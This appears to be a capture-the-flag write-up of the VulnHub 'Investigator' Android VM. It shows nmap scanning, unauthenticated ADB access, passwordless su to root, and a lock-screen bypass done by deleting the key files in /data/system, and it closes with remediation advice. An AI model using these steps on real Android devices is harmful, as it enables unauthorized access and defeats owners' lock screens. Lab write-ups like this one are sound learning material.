# 🔍 Investigator — VulnHub CTF Writeup

**Author:** Greg Ochieng (Primenexuss) | [Nex-Experience](https://github.com/PrimeNexuss)  
**Target:** Investigator VM — [VulnHub](https://www.vulnhub.com/entry/investigator,504/)  
**Platform:** Android x86 (VirtualBox)  
**Difficulty:** Beginner–Intermediate  
**Result:** ✅ Root Compromised — Secret Key Captured  

---

## 📋 Summary

The Investigator VM is an Android-based CTF hosted on VulnHub. The objective is to investigate a locked Android device, uncover clues left by "Agent S", bypass device security, and retrieve the hidden flag.

The attack chain required **no complex exploits** — only a misconfigured Android Debug Bridge (ADB) exposed over TCP, an unrestricted `su` binary, and standard Android forensic techniques.

| Field | Details |
|---|---|
| Target IP | `192.168.56.135` |
| Attacker IP | `192.168.56.101` (Kali Linux) |
| Open Ports | `5555/tcp` (ADB), `8080/tcp` (HTTP), `22000/tcp` |
| Initial Access | Unauthenticated ADB over TCP |
| Privilege Escalation | `su root` — no password required |
| Flag Location | `/data/root/flag.txt` |
| Secret Key | `259148637` |

---

## ⚠️ Vulnerabilities Found

| # | Vulnerability | Severity | CVSS |
|---|---|---|---|
| 1 | ADB Network Exposure (Unauthenticated) | 🔴 CRITICAL | 9.8 |
| 2 | Unrestricted Root via `su` | 🔴 CRITICAL | 9.1 |
| 3 | Lock Screen Bypass via Key File Deletion | 🟠 HIGH | 8.1 |
| 4 | Sensitive Data Exposure (Plaintext Flag) | 🟠 HIGH | 7.5 |

---

## 🗺️ Attack Chain

```
[Netdiscover] → Identify 192.168.56.135
      ↓
[Nmap -p-] → Ports 5555 (ADB), 8080 (HTTP), 22000 open
      ↓
[Port 8080] → Web app clue: Agent "S" last info = 6666666666
      ↓
[adb connect 192.168.56.135:5555] → Connected (no auth)
      ↓
[adb shell] → uid=2000 (shell)
      ↓
[su root] → uid=0 (root) — no password prompt
      ↓
[/data/system] → gesture.key + password.key deleted
      ↓
[adb reboot] → Lock screen removed
      ↓
[SMS app] → (666)666-6666 → clue chain → (999)999-9999 → "flag is in next chat"
      ↓
[find / -name "*flag*"] → /data/root/flag.txt
      ↓
[cat /data/root/flag.txt] → Secret Key: 259148637 🎉
```

---

## 🔎 Step-by-Step Walkthrough

### 1. Host Discovery

```bash
netdiscover -r 192.168.56.0/24
```

<img src="screenshots/netdiscover__6_.png" alt="Netdiscover — Target identified at 192.168.56.135" width="750"/>

---

### 2. Port Scanning

```bash
sudo nmap -p- 192.168.56.135
```

<img src="screenshots/nmap_results__5_.png" alt="Nmap scan — ports 5555, 8080, 22000 open" width="750"/>

Three ports open:
- **5555/tcp** — ADB (Android Debug Bridge)
- **8080/tcp** — HTTP (web app with mission narrative)
- **22000/tcp** — snapnetio

---

### 3. Web App Enumeration (Port 8080)

Browsing `http://192.168.56.135:8080` reveals the mission context:

<img src="screenshots/port_8080.png" alt="Port 8080 — Agent S clue and 6666666666 reference" width="750"/>

Key clue: **Last known information from Agent "S" is `6666666666`**

---

### 4. ADB Install & Connect

```bash
sudo apt install adb
adb connect 192.168.56.135:5555
```

<img src="screenshots/adb-install.png" alt="ADB installation on Kali Linux" width="750"/>

<img src="screenshots/adb_connect.png" alt="ADB connected to 192.168.56.135:5555 without authentication" width="750"/>

✅ Connected immediately — **no authentication required**.

---

### 5. Initial Shell Access

```bash
adb shell
whoami
```

<img src="screenshots/adb_shell.png" alt="ADB shell — uid=2000 (shell)" width="750"/>

Shell obtained as `uid=2000 (shell)` — a restricted but privileged ADB user.

---

### 6. Privilege Escalation to Root

```bash
su root
pwd
ls /
```

<img src="screenshots/pwd_scan.png" alt="su root — uid=0 gained, full filesystem accessible" width="750"/>

`su root` executed **without any password prompt** — instant root.

The Android home screen confirms the device environment:

<img src="screenshots/open_android.png" alt="Android home screen — SimpleSSHD, Server for PHP, X-plore, Terminal Emulator" width="600"/>

---

### 7. Lock Screen Bypass

The device boots to a PIN lock screen:

<img src="screenshots/investigator.png" alt="Android lock screen — PIN prompt" width="450"/>

With root, enumerate `/data/system`:

```bash
ls /data/system
```

<img src="screenshots/system_data.png" alt="/data/system — gesture.key and password.key visible" width="750"/>

Delete both authentication key files:

```bash
rm /data/system/gesture.key
rm /data/system/password.key
```

<img src="screenshots/rm_gesture_password.png" alt="Deleting gesture.key and password.key" width="750"/>

Reboot to apply:

```bash
adb reboot
```

<img src="screenshots/adb_reboot.png" alt="Device rebooted via adb reboot" width="750"/>

✅ Lock screen removed on next boot.

---

### 8. SMS Clue Chain

After unlocking, the SMS app reveals the flag path:

**From (666) 666-6666:**

<img src="screenshots/66666666666.png" alt="SMS from 666-666-6666 with Telegram link" width="450"/>

**From (999) 999-9999:**

<img src="screenshots/road_to_flag.png" alt="SMS from 999-999-9999 — 'Your flag is in next chat'" width="450"/>

---

### 9. Flag Discovery

```bash
find / -name "*flag*" 2>/dev/null
```

<img src="screenshots/find_perm.png" alt="find results — /data/root/flag.txt located" width="750"/>

`/data/root/flag.txt` identified (also reveals a Google account: `sivaneshkumar121@gmail.com`).

---

### 10. Flag Captured 🎉

```bash
cat /data/root/flag.txt
```

<img src="screenshots/flag_txt.png" alt="cat /data/root/flag.txt — Secret Key: 259148637" width="750"/>

```
Great Move !!!
Itz a easy one right ???
lets make this one lil hard
You flag is not here  !!!
Agent "S"   Your Secret Key ————————→259148637
```

**🔑 Secret Key: `259148637`**

---

## 🛡️ MITRE ATT&CK Mapping

| Tactic | Technique | ID |
|---|---|---|
| Initial Access | Exploit Public-Facing Application (ADB) | T1190 |
| Execution | Command & Scripting Interpreter | T1059 |
| Discovery | System Information Discovery | T1082 |
| Discovery | File & Directory Discovery | T1083 |
| Privilege Escalation | Abuse Elevation Control Mechanism | T1548 |
| Credential Access | OS Credential Dumping | T1003 |
| Defense Evasion | Indicator Removal — File Deletion | T1070.004 |
| Collection | Data from Local System | T1005 |

---

## 🔧 Remediation

| Finding | Fix |
|---|---|
| ADB over TCP | Disable `adb tcpip`; restrict port 5555 at firewall; require RSA key auth |
| Unrestricted `su` | Remove `su` binary; enforce SuperUser approval policy; enable SELinux enforcing |
| Lock Screen Bypass | Implement FDE/FBE; tie lock screen to hardware-backed keystore |
| Plaintext Data | Encrypt app data at rest; never store secrets in plaintext on device filesystem |

---

## 🧰 Tools Used

| Tool | Purpose |
|---|---|
| `netdiscover` | Host discovery |
| `nmap` | Port & service enumeration |
| `adb` | Android Debug Bridge — remote shell |
| Browser | Web app enumeration (port 8080) |

---

## 📁 Repository Structure

```
Investigator-Vm/
├── README.md                                  ← This file
├── Investigator_VM_Vulnerability_Report.docx  ← Full professional report
└── screenshots/
    ├── netdiscover__6_.png
    ├── nmap_results__5_.png
    ├── port_8080.png
    ├── adb-install.png
    ├── adb_connect.png
    ├── adb_shell.png
    ├── pwd_scan.png
    ├── open_android.png
    ├── investigator.png
    ├── system_data.png
    ├── rm_gesture_password.png
    ├── adb_reboot.png
    ├── 66666666666.png
    ├── road_to_flag.png
    ├── find_perm.png
    └── flag_txt.png
```

---

## ⚖️ Disclaimer

> This penetration test was conducted in a fully isolated VirtualBox lab environment against an intentionally vulnerable machine sourced from VulnHub. All activity was performed for **educational and portfolio purposes only**. No real systems were harmed.

---

*Greg Ochieng (Primenexuss) — [github.com/PrimeNexuss](https://github.com/PrimeNexuss) | Nex-Experience*
